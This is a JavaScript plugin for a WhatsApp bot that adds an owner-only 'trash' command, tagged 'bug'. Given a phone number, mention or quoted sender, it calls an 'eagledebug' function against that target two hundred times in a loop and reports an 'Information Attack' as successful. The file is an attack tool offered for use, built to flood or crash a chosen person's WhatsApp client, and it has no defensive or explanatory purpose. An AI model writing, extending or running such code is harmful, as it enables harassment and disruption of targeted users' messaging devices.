const axios = require("axios");
 
let eagleplug = async (m, { eagledebug,reply,text,isOwner,prefix,command,conn,sleep }) => {
if (!isOwner) return reply(global.mess.owner)

let client = m.mentionedJid[0]
  ? m.mentionedJid[0]
  : m.quoted && m.quoted.sender
    ? m.quoted.sender
    : text
      ? text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
      : null

if (!client || client === '@s.whatsapp.net') return reply(`*Format Invalid!*\nUse: ${prefix + command} 254xxx\nOr reply to their message + ${prefix + command}`)
let isTarget = client.includes('@') ? client : client + "@s.whatsapp.net"
await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
  let process = `*Information Attack*
* Sender : ${m.pushName}
* Target : ${client}
* Status : ⏳ Processing...
`
await conn.sendMessage(m.chat, { react: { text: '🆘', key: m.key } }); 
reply(process) 
for (let r = 0; r < 50; r++) {
await eagledebug(isTarget);
await sleep(5000)
await eagledebug(isTarget);
await eagledebug(isTarget);
await sleep(5000)
await eagledebug(isTarget);
}

let put = `*Information Attack*
* Target : ${client}
* Status : Success
`
await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } }); 
reply(put)
};  
eagleplug.help = ['trash']
eagleplug.tags = ['bug']
eagleplug.command = ['trash']
 
module.exports = eagleplug;
